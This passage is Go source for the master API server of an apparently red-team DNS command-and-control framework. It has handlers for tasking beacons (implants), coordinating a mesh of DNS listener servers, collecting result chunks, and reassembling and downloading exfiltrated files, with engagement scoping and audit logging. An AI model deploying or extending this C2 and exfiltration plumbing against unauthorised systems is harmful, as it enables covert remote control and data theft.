			api.sendError(w, http.StatusNotFound, "task not found")
		} else {
			api.sendError(w, http.StatusInternalServerError, "failed to retrieve task")
		}
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Task details retrieved: %s (status: %s)\n", taskID, task.Status)
	}

	api.sendJSON(w, task)
}

// handleGetTaskStatus returns the current status of a task
func (api *APIServer) handleGetTaskStatus(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	// Get task from database (lightweight query, no result data)
	task, err := api.db.GetTaskWithResult(taskID)
	if err != nil {
		if err.Error() == "task not found" {
			api.sendError(w, http.StatusNotFound, "task not found")
		} else {
			api.sendError(w, http.StatusInternalServerError, "failed to retrieve task")
		}
		return
	}

	// Return just the status
	api.sendJSON(w, map[string]interface{}{
		"status": task.Status,
	})
}

// handleGetTaskResult returns the result for a specific task
func (api *APIServer) handleGetTaskResult(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	resultData, isComplete, err := api.db.GetTaskResult(taskID)

	if err != nil {
		if err.Error() == "no result found" {
			api.sendError(w, http.StatusNotFound, "result not found")
		} else {
			api.sendError(w, http.StatusInternalServerError, "failed to retrieve result")
		}
		return
	}

	if !isComplete {
		// Partial result - return progress
		received, total, _ := api.db.GetTaskResultProgress(taskID)
		api.sendJSON(w, map[string]interface{}{
			"task_id":      taskID,
			"is_complete":  false,
			"progress":     fmt.Sprintf("%d/%d chunks", received, total),
			"received":     received,
			"total_chunks": total,
		})
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Task result retrieved: %s (%d bytes)\n", taskID, len(resultData))
	}

	// Complete result
	api.sendJSON(w, map[string]interface{}{
		"task_id":     taskID,
		"is_complete": true,
		"result":      resultData,
		"size":        len(resultData),
	})
}

// handleGetTasksForDNSServer returns pending tasks for a specific DNS server
func (api *APIServer) handleGetTasksForDNSServer(w http.ResponseWriter, r *http.Request) {
	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	tasks, err := api.db.GetTasksForDNSServer(dnsServerID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve tasks")
		return
	}

	// CRITICAL FIX: Don't mark tasks as 'sent' when polled by DNS server
	// Tasks should remain 'pending' until actually delivered to beacon in handleCheckin
	// This allows Shadow Mesh to work correctly - any DNS server can deliver the task
	// DNS servers have deduplication logic in AddTaskFromMaster to prevent re-queueing
	//
	// Previous behavior would mark tasks 'sent' immediately on poll, which meant:
	// 1. Server A polls, gets task T1, Archon marks T1 as 'sent'
	// 2. Beacon checks into Server B (Shadow Mesh rotation)
	// 3. Server B polls, gets nothing (T1 already 'sent')
	// 4. Task stuck on Server A until beacon contacts it
	//
	// Fixed behavior: task remains 'pending' until delivered, any server can deliver it

	if api.config.Debug && len(tasks) > 0 {
		fmt.Printf("[API] Returning %d task(s) to DNS server %s (status: pending)\n", len(tasks), dnsServerID)
	}

	// Return tasks array directly (not wrapped in object)
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(tasks)
}

// handleGetBeaconsForDNSServer returns all active beacons (for cross-server awareness)
// This allows DNS servers to know about beacons registered on other servers
func (api *APIServer) handleGetBeaconsForDNSServer(w http.ResponseWriter, r *http.Request) {
	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// Get all active beacons from master (active = seen in last 10 minutes)
	beacons, err := api.db.GetActiveBeacons(10)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve beacons")
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Beacon list requested by DNS server %s: %d active beacons\n",
			dnsServerID, len(beacons))
	}

	api.sendJSON(w, beacons)
}

// handleDNSServerRegistration handles DNS server registration/heartbeat
// Returns the list of all active DNS domains for the server to use
func (api *APIServer) handleDNSServerRegistration(w http.ResponseWriter, r *http.Request) {
	var req struct {
		ServerID string `json:"server_id"`
		Domain   string `json:"domain"`
		Address  string `json:"address"`
		APIKey   string `json:"api_key"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	// Validate required fields
	if req.ServerID == "" || req.Domain == "" || req.APIKey == "" {
		api.sendError(w, http.StatusBadRequest, "missing required fields: server_id, domain, api_key")
		return
	}

	// Verify API key matches (auth middleware may have bypassed for first registration)
	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID != req.ServerID {
		api.sendError(w, http.StatusUnauthorized, "server_id mismatch")
		return
	}

	// The builder pre-provisions the record and credentials before producing the
	// listener artifact. Middleware has already authenticated those credentials;
	// registration is therefore a metadata refresh, never an enrollment path.
	existingValid, err := api.db.VerifyDNSServerAPIKey(req.ServerID, req.APIKey)
	if err != nil || !existingValid {
		api.sendError(w, http.StatusUnauthorized, "invalid credentials")
		return
	}
	if api.config.Debug {
		fmt.Printf("[API] DNS server re-registration: %s (%s)\n", req.ServerID, req.Domain)
	}

	// Update or insert DNS server record
	err = api.db.RegisterDNSServer(req.ServerID, req.Domain, req.Address, req.APIKey)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to register DNS server")
		if api.config.Debug {
			fmt.Printf("[API] DNS server registration error: %v\n", err)
		}
		return
	}

	// Get all active DNS domains to return
	servers, err := api.db.GetActiveDNSServers()
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve DNS servers")
		return
	}

	// Extract domain list
	domains := make([]string, 0, len(servers))
	for _, server := range servers {
		if server.Domain != "" {
			domains = append(domains, server.Domain)
		}
	}

	if api.config.Debug {
		fmt.Printf("[API] DNS server registered: %s (%s) - returning %d active domains\n",
			req.ServerID, req.Domain, len(domains))
	}

	api.sendSuccess(w, "DNS server registered", map[string]interface{}{
		"server_id": req.ServerID,
		"domain":    req.Domain,
		"domains":   domains,
	})
}

// handleGetTaskStatusesForDNSServer returns completed/failed task statuses for DNS servers
// This allows DNS servers to clear beacon.CurrentTask when Master completes task reassembly
func (api *APIServer) handleGetTaskStatusesForDNSServer(w http.ResponseWriter, r *http.Request) {
	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// Get tasks with completed/failed/partial status that haven't been synced yet
	tasks, err := api.db.GetCompletedTasksForSync(dnsServerID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve task statuses")
		return
	}

	if api.config.Debug && len(tasks) > 0 {
		fmt.Printf("[API] Returning %d completed task status(es) to DNS server %s\n", len(tasks), dnsServerID)
	}

	// Return tasks first, then mark as synced — if the response fails,
	// the DNS server will re-request and get the same tasks
	w.Header().Set("Content-Type", "application/json")
	if err := json.NewEncoder(w).Encode(tasks); err != nil {
		return
	}

	if len(tasks) > 0 {
		taskIDs := make([]string, 0, len(tasks))
		for _, task := range tasks {
			taskIDs = append(taskIDs, task.TaskID)
		}
		if err := api.db.MarkTasksAsSynced(dnsServerID, taskIDs); err != nil {
			fmt.Printf("[API] Warning: failed to mark tasks as synced for %s: %v\n", dnsServerID, err)
		}
	}
}

// handleMarkTaskDelivered marks a task as delivered by a DNS server
// This is called when a DNS server delivers a task to a beacon (atomically claims it)
func (api *APIServer) handleMarkTaskDelivered(w http.ResponseWriter, r *http.Request) {
	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	var req struct {
		TaskID string `json:"task_id"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.TaskID == "" {
		api.sendError(w, http.StatusBadRequest, "task_id is required")
		return
	}

	// Atomically mark task as delivered
	claimed, err := api.db.MarkTaskDelivered(req.TaskID, dnsServerID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to mark task as delivered")
		if api.config.Debug {
			fmt.Printf("[API] Error marking task delivered: %v\n", err)
		}
		return
	}

	if api.config.Debug {
		if claimed {
			fmt.Printf("[API] Task %s delivered by DNS server %s\n", req.TaskID, dnsServerID)
		} else {
			fmt.Printf("[API] Task %s already delivered by another DNS server\n", req.TaskID)
		}
	}

	if claimed {
		if task, tErr := api.db.GetTaskWithResult(req.TaskID); tErr == nil {
			BroadcastTaskUpdate(map[string]interface{}{
				"task_id":   req.TaskID,
				"beacon_id": task.BeaconID,
				"status":    "sent",
			})
		}
	}

	api.sendSuccess(w, "task marked as delivered", map[string]interface{}{
		"task_id": req.TaskID,
		"claimed": claimed,
	})
}

// handleSubmitResult processes a task result from a DNS server
// Handles both single-chunk and multi-chunk results from distributed DNS servers
func (api *APIServer) handleSubmitResult(w http.ResponseWriter, r *http.Request) {
	var req ResultSubmitRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// Shadow Mesh / dual: results may be relayed by a listener that did not
	// deliver the task, and a listener may not have synced it yet. Enforce
	// task-to-beacon ownership here, the authoritative store, so a beacon
	// cannot write results into another beacon's task.
	task, taskErr := api.db.GetTaskWithResult(req.TaskID)
	if taskErr != nil {
		api.sendError(w, http.StatusNotFound, "task not found")
		return
	}
	if task.BeaconID != req.BeaconID {
		api.sendError(w, http.StatusForbidden, "result does not belong to this beacon")
		return
	}

	// Store the result chunk in master database
	err := api.db.SaveResultChunk(
		req.TaskID,
		req.BeaconID,
		dnsServerID,
		req.ChunkIndex,
		req.TotalChunks,
		req.Data,
	)

	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to store result chunk")
		if api.config.Debug {
			fmt.Printf("[API] Error storing result chunk: %v\n", err)
		}
		return
	}

	// NEW THREE-PHASE PROTOCOL: Tasks are NEVER complete until RESULT_COMPLETE message arrives
	// This prevents premature completion when failure messages arrive before real results
	// Always return task_complete=false for chunk submissions
	taskComplete := false

	if api.config.Debug {
		if req.TotalChunks == 1 {
			fmt.Printf("[API] Complete result from DNS server %s: Task %s (%d bytes) [task_complete=%v]\n",
				dnsServerID, req.TaskID, len(req.Data), taskComplete)
		} else {
			// Check progress for multi-chunk results
			received, total, _ := api.db.GetTaskResultProgress(req.TaskID)
			fmt.Printf("[API] Result chunk from DNS server %s: Task %s, chunk %d/%d (progress: %d/%d) [task_complete=%v]\n",
				dnsServerID, req.TaskID, req.ChunkIndex, req.TotalChunks, received, total, taskComplete)
		}
	}

	api.sendSuccess(w, "result recorded", map[string]interface{}{
		"task_id":       req.TaskID,
		"chunk_index":   req.ChunkIndex,
		"total_chunks":  req.TotalChunks,
		"task_complete": taskComplete,
	})
}

// handleResultComplete processes the completion message from DNS server
// This is called when beacon sends RESULT_COMPLETE after all chunks are transmitted
// Master should now assemble the result (if multi-chunk) and mark task as completed
func (api *APIServer) handleResultComplete(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID string `json:"dns_server_id"`
		APIKey      string `json:"api_key"`
		TaskID      string `json:"task_id"`
		BeaconID    string `json:"beacon_id"`
		TotalChunks int    `json:"total_chunks"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	// Enforce task-to-beacon ownership before completing (see handleSubmitResult).
	task, taskErr := api.db.GetTaskWithResult(req.TaskID)
	if taskErr != nil {
		api.sendError(w, http.StatusNotFound, "task not found")
		return
	}
	if task.BeaconID != req.BeaconID {
		api.sendError(w, http.StatusForbidden, "completion does not belong to this beacon")
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Completion signal from DNS server %s: Task %s (%d chunks)\n",
			req.DNSServerID, req.TaskID, req.TotalChunks)
	}

	// Trigger reassembly if needed (for multi-chunk results)
	// The database will check if all chunks are present and assemble them
	if err := api.db.MarkTaskCompleteFromBeacon(req.TaskID, req.BeaconID, req.TotalChunks); err != nil {
		// Always log the actual error for debugging
		fmt.Printf("[API] Error processing completion for task %s: %v\n", req.TaskID, err)
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to process completion: %v", err))
		return
	}

	BroadcastTaskUpdate(map[string]interface{}{
		"task_id":   req.TaskID,
		"beacon_id": req.BeaconID,
		"status":    "completed",
	})

	api.sendSuccess(w, "completion recorded", map[string]interface{}{
		"task_id":      req.TaskID,
		"total_chunks": req.TotalChunks,
	})
}

// handleSubmitExfilChunk stores a dedicated exfil chunk forwarded by a DNS server.
func (api *APIServer) handleSubmitExfilChunk(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID string `json:"dns_server_id"`
		APIKey      string `json:"api_key"`
		SessionID   string `json:"session_id"`
		JobID       string `json:"job_id"`
		ChunkIndex  int    `json:"chunk_index"`
		TotalChunks int    `json:"total_chunks"`
		PayloadB64  string `json:"payload_b64"`
		FileName    string `json:"file_name"`
		FileSize    int64  `json:"file_size"`
		IsFinal     bool   `json:"is_final"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	if req.SessionID == "" {
		api.sendError(w, http.StatusBadRequest, "session_id is required")
		return
	}

	// Handle metadata-only frames (empty payload, used to register TotalChunks/FileName/FileSize)
	if req.PayloadB64 == "" {
		// This is a header/metadata frame - just update transfer metadata, don't store a chunk
		transfer, err := api.db.EnsureExfilTransfer(req.SessionID, req.JobID, dnsServerID, req.FileName, req.FileSize, req.TotalChunks)
		if err != nil {
			api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to update exfil metadata: %v", err))
			return
		}
		response := map[string]interface{}{
			"session_id": req.SessionID,
			"ack_next":   true,
			"completed":  false,
		}
		if transfer != nil {
			response["transfer"] = transfer
			response["status"] = transfer.Status
			response["total_chunks"] = transfer.TotalChunks
		}
		api.sendSuccess(w, "exfil metadata recorded", response)
		return
	}

	payload, err := base64.StdEncoding.DecodeString(req.PayloadB64)
	if err != nil {
		api.sendError(w, http.StatusBadRequest, "payload_b64 must be valid base64")
		return
	}

	transfer, completed, err := api.db.StoreExfilChunk(&ExfilChunkStoreRequest{
		SessionID:   req.SessionID,
		JobID:       req.JobID,
		DNSServerID: dnsServerID,
		ChunkIndex:  req.ChunkIndex,
		TotalChunks: req.TotalChunks,
		FileName:    req.FileName,
		FileSize:    req.FileSize,
		Payload:     payload,
	})
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to store exfil chunk: %v", err))
		return
	}

	response := map[string]interface{}{
		"session_id": req.SessionID,
		"ack_next":   true,
		"completed":  completed,
	}
	if transfer != nil {
		response["transfer"] = transfer
		response["status"] = transfer.Status
		response["received_chunks"] = transfer.ReceivedChunks
		response["total_chunks"] = transfer.TotalChunks
	}

	api.sendSuccess(w, "exfil chunk recorded", response)
}

// handleRegisterExfilTag registers a short tag for an exfil session.
func (api *APIServer) handleRegisterExfilTag(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Tag       string `json:"tag"`
		SessionID string `json:"session_id"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.Tag == "" || req.SessionID == "" {
		api.sendError(w, http.StatusBadRequest, "tag and session_id are required")
		return
	}

	if err := api.db.RegisterExfilSessionTag(req.Tag, req.SessionID); err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to register tag: %v", err))
		return
	}

	api.sendSuccess(w, "tag registered", nil)
}

// handleSubmitExfilChunkByTag submits an exfil chunk using a short tag.
func (api *APIServer) handleSubmitExfilChunkByTag(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID string `json:"dns_server_id"`
		Tag         string `json:"tag"`
		ChunkIndex  int    `json:"chunk_index"`
		PayloadB64  string `json:"payload_b64"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	if req.Tag == "" || req.PayloadB64 == "" {
		api.sendError(w, http.StatusBadRequest, "tag and payload_b64 are required")
		return
	}

	// Resolve tag to session ID
	sessionID, err := api.db.GetExfilSessionIDByTag(req.Tag)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to resolve tag: %v", err))
		return
	}
	if sessionID == "" {
		api.sendError(w, http.StatusNotFound, "tag not found")
		return
	}

	payload, err := base64.StdEncoding.DecodeString(req.PayloadB64)
	if err != nil {
		api.sendError(w, http.StatusBadRequest, "payload_b64 must be valid base64")
		return
	}

	// Store the chunk using the resolved session ID
	transfer, completed, err := api.db.StoreExfilChunk(&ExfilChunkStoreRequest{
		SessionID:   sessionID,
		DNSServerID: dnsServerID,
		ChunkIndex:  req.ChunkIndex,
		Payload:     payload,
	})
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to store exfil chunk: %v", err))
		return
	}

	response := map[string]interface{}{
		"session_id": sessionID,
		"ack_next":   true,
		"completed":  completed,
	}
	if transfer != nil {
		response["transfer"] = transfer
		response["status"] = transfer.Status
		response["received_chunks"] = transfer.ReceivedChunks
		response["total_chunks"] = transfer.TotalChunks
	}

	api.sendSuccess(w, "exfil chunk recorded", response)
}

// handleExfilCompleteByTag records completion signal for a dedicated exfil session using a tag.
func (api *APIServer) handleExfilCompleteByTag(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID string `json:"dns_server_id"`
		Tag         string `json:"tag"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	if req.Tag == "" {
		api.sendError(w, http.StatusBadRequest, "tag is required")
		return
	}

	// Resolve tag to session ID
	sessionID, err := api.db.GetExfilSessionIDByTag(req.Tag)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to resolve tag: %v", err))
		return
	}
	if sessionID == "" {
		api.sendError(w, http.StatusNotFound, "tag not found")
		return
	}

	// Look up existing transfer to get TotalChunks if we don't have it in the request
	// This handles Shadow Mesh where metadata went to a different DNS server than completion
	existingTransfer, transferErr := api.db.GetExfilTransfer(sessionID)
	if transferErr != nil && existingTransfer == nil {
		LogWarn("GetExfilTransfer failed for %s: %v", sessionID, transferErr)
	}
	totalChunks := 0
	var fileName string
	var fileSize int64
	if existingTransfer != nil {
		totalChunks = existingTransfer.TotalChunks
		fileName = existingTransfer.FileName
		fileSize = existingTransfer.FileSize
	}

	// Mark as complete (trigger assembly check)
	transfer, err := api.db.MarkExfilTransferComplete(&ExfilCompletionRecord{
		SessionID:   sessionID,
		SourceDNS:   dnsServerID,
		TotalChunks: totalChunks,
		FileName:    fileName,
		FileSize:    fileSize,
	})
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to finalize exfil transfer: %v", err))
		return
	}

	api.sendSuccess(w, "exfil transfer updated", map[string]interface{}{
		"session_id": sessionID,
		"transfer":   transfer,
	})
}

// handleExfilComplete records completion metadata for a dedicated exfil session.
func (api *APIServer) handleExfilComplete(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID    string `json:"dns_server_id"`
		APIKey         string `json:"api_key"`
		SessionID      string `json:"session_id"`
		JobID          string `json:"job_id"`
		FileName       string `json:"file_name"`
		FileSize       int64  `json:"file_size"`
		TotalChunks    int    `json:"total_chunks"`
		ReceivedChunks int    `json:"received_chunks"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.SessionID == "" {
		api.sendError(w, http.StatusBadRequest, "session_id is required")
		return
	}

	sourceDNS := r.Header.Get("X-DNS-Server-ID")
	if sourceDNS == "" {
		sourceDNS = req.DNSServerID
	}

	transfer, err := api.db.MarkExfilTransferComplete(&ExfilCompletionRecord{
		SessionID:   req.SessionID,
		JobID:       req.JobID,
		TotalChunks: req.TotalChunks,
		FileName:    req.FileName,
		FileSize:    req.FileSize,
		SourceDNS:   sourceDNS,
	})
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to finalize exfil transfer: %v", err))
		return
	}

	api.sendSuccess(w, "exfil transfer updated", map[string]interface{}{
		"session_id": req.SessionID,
		"transfer":   transfer,
	})
}

// handleSubmitProgress processes task progress updates from DNS servers
func (api *APIServer) handleSubmitProgress(w http.ResponseWriter, r *http.Request) {
	var req TaskProgressRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// Update task progress in database
	err := api.db.UpdateTaskProgress(
		req.TaskID,
		req.BeaconID,
		dnsServerID,
		req.ReceivedChunks,
		req.TotalChunks,
		req.Status,
	)

	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to update progress")
		if api.config.Debug {
			fmt.Printf("[API] Error updating progress: %v\n", err)
		}
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Progress update from %s: Task %s - %d/%d chunks (%s)\n",
			dnsServerID, req.TaskID, req.ReceivedChunks, req.TotalChunks, req.Status)
	}

	api.sendSuccess(w, "progress updated", nil)
}

// handleGetTaskProgress returns progress information for a specific task
func (api *APIServer) handleGetTaskProgress(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	progress, err := api.db.GetTaskProgressFromResults(taskID)

	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve progress")
		return
	}

	api.sendJSON(w, progress)
}

// handleDeleteTask deletes a task (for canceling pending tasks or cleanup)
func (api *APIServer) handleDeleteTask(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")

	// Delete the task
	if err := api.db.DeleteTask(taskID); err != nil {
		if err.Error() == "task not found" {
			api.sendError(w, http.StatusNotFound, "task not found")
		} else {
			if api.config.Debug {
				fmt.Printf("[API] Failed to delete task %s: %v\n", taskID, err)
			}
			api.sendError(w, http.StatusInternalServerError, "failed to delete task")
		}
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Task %s deleted by %s\n", taskID, username)
	}

	// Log audit event
	api.db.LogAuditEvent(operatorID, "task_delete", "task", taskID,
		fmt.Sprintf("Deleted task %s", taskID), r.RemoteAddr)

	api.sendSuccess(w, "task deleted", map[string]interface{}{
		"task_id": taskID,
	})
}

// handleDeleteBeacon deletes a beacon and all its associated tasks/results
func (api *APIServer) handleDeleteBeacon(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")

	// Delete the beacon
	if err := api.db.DeleteBeacon(beaconID); err != nil {
		if err.Error() == "beacon not found" {
			api.sendError(w, http.StatusNotFound, "beacon not found")
		} else {
			if api.config.Debug {
				fmt.Printf("[API] Failed to delete beacon %s: %v\n", beaconID, err)
			}
			api.sendError(w, http.StatusInternalServerError, "failed to delete beacon")
		}
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Beacon %s deleted by %s\n", beaconID, username)
	}

	// Log audit event
	api.db.LogAuditEvent(operatorID, "beacon_delete", "beacon", beaconID,
		fmt.Sprintf("Deleted beacon %s and all associated tasks", beaconID), r.RemoteAddr)

	api.sendSuccess(w, "beacon deleted", map[string]interface{}{
		"beacon_id": beaconID,
	})
}

// handleDeleteDNSServer removes a DNS server from the mesh
func (api *APIServer) handleDeleteDNSServer(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	serverID := vars["id"]

	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")

	if err := api.db.DeleteDNSServer(serverID); err != nil {
		if err.Error() == "dns server not found" {
			api.sendError(w, http.StatusNotFound, "dns server not found")
		} else {
			if api.config.Debug {
				fmt.Printf("[API] Failed to delete DNS server %s: %v\n", serverID, err)
			}
			api.sendError(w, http.StatusInternalServerError, "failed to delete DNS server")
		}
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] DNS server %s deleted by %s\n", serverID, username)
	}

	api.db.LogAuditEvent(operatorID, "dns_server_delete", "dns_server", serverID,
		fmt.Sprintf("Deleted DNS server %s from mesh", serverID), r.RemoteAddr)

	BroadcastDNSServerUpdate(map[string]interface{}{
		"action":    "deleted",
		"server_id": serverID,
	})

	api.sendSuccess(w, "dns server deleted", map[string]interface{}{
		"server_id": serverID,
	})
}

// handleStats returns master server statistics
func (api *APIServer) handleStats(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	var stats DatabaseStats
	var err error
	if scope != "" {
		stats, err = api.getDatabaseStatsForEngagement(scope)
	} else {
		stats, err = api.db.GetDatabaseStats()
	}
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve stats")
		return
	}

	api.sendJSON(w, stats)
}

// handleTimeline returns operation timeline events
func (api *APIServer) handleTimeline(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	limit := 100
	if limitStr := r.URL.Query().Get("limit"); limitStr != "" {
		if parsed, err := strconv.Atoi(limitStr); err == nil && parsed > 0 && parsed <= 500 {
			limit = parsed
		}
	}

	events, err := api.db.GetTimeline(limit)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve timeline")
		return
	}
	events = api.filterTimelineByScope(events, scope)

	api.sendSuccess(w, "timeline retrieved", map[string]interface{}{
		"events": events,
		"count":  len(events),
	})
}

// Exfiltration endpoints

func (api *APIServer) handleListExfilTransfers(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	limit := 100
	if limitStr := r.URL.Query().Get("limit"); limitStr != "" {
		if parsed, err := strconv.Atoi(limitStr); err == nil && parsed > 0 && parsed <= 500 {
			limit = parsed
		}
	}

	offset := 0
	if offsetStr := r.URL.Query().Get("offset"); offsetStr != "" {
		if parsed, err := strconv.Atoi(offsetStr); err == nil && parsed >= 0 {
			offset = parsed
		}
	}

	transfers, err := api.db.ListExfilTransfers(limit, offset)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to list exfil transfers")
		return
	}
	transfers = api.filterExfilTransfers(transfers, scope)

	api.sendSuccess(w, "exfil transfers retrieved", map[string]interface{}{
		"transfers": transfers,
		"pagination": map[string]interface{}{
			"limit":  limit,
			"offset": offset,
			"count":  len(transfers),
		},
	})
}

func (api *APIServer) handleGetExfilTransfer(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	vars := mux.Vars(r)
	sessionID := vars["id"]
	if sessionID == "" {
		api.sendError(w, http.StatusBadRequest, "session_id is required")
		return
	}
	if !api.scopedExfilExists(sessionID, scope) {
		api.sendError(w, http.StatusNotFound, "exfil transfer not found")
		return
	}

	transfer, err := api.db.GetExfilTransfer(sessionID)
	if err != nil {
		if strings.Contains(strings.ToLower(err.Error()), "not found") {
			api.sendError(w, http.StatusNotFound, "exfil transfer not found")
		} else {
			api.sendError(w, http.StatusInternalServerError, "failed to load exfil transfer")
		}
		return
	}

	api.sendSuccess(w, "exfil transfer retrieved", transfer)
}

func downloadDisposition(fileName string) (string, string) {
	safeName := filepath.Base(strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f || r == '"' || r == '\\' {
			return -1
		}
		return r
	}, fileName))
	if safeName == "" || safeName == "." {
		safeName = "artifact.bin"
	}
	disposition := mime.FormatMediaType("attachment", map[string]string{"filename": safeName})
	if disposition == "" {
		return `attachment; filename="artifact.bin"`, "artifact.bin"
	}
	return disposition, safeName
}

func (api *APIServer) handleDownloadExfilArtifact(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	vars := mux.Vars(r)
	sessionID := vars["id"]
	if sessionID == "" {
		api.sendError(w, http.StatusBadRequest, "session_id is required")
		return
	}
	if !api.scopedExfilExists(sessionID, scope) {
		api.sendError(w, http.StatusNotFound, "exfil transfer not found")
		return
	}

	data, fileName, sha, err := api.db.GetExfilArtifact(sessionID)
	if err != nil {
		if strings.Contains(strings.ToLower(err.Error()), "not found") {
			api.sendError(w, http.StatusNotFound, err.Error())
		} else {
			api.sendError(w, http.StatusInternalServerError, "failed to load exfil artifact")
		}
		return
	}

	if fileName == "" {
		fileName = sessionID + ".bin"
	}

	disposition, safeName := downloadDisposition(fileName)
	reader := bytes.NewReader(data)
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", disposition)
	w.Header().Set("Cache-Control", "no-store")
	if sha != "" {
		w.Header().Set("X-Exfil-SHA256", sha)
	}
	w.Header().Set("Content-Length", strconv.Itoa(len(data)))
	http.ServeContent(w, r, safeName, time.Now(), reader)
}

// Stager Management Handlers

// handleListClientBinaries returns all stored client binaries from the database
func (api *APIServer) handleListClientBinaries(w http.ResponseWriter, r *http.Request) {
	// Query client binaries from database (where they're stored with chunks)
	binaries, err := api.db.GetClientBinaries()
	if err != nil {
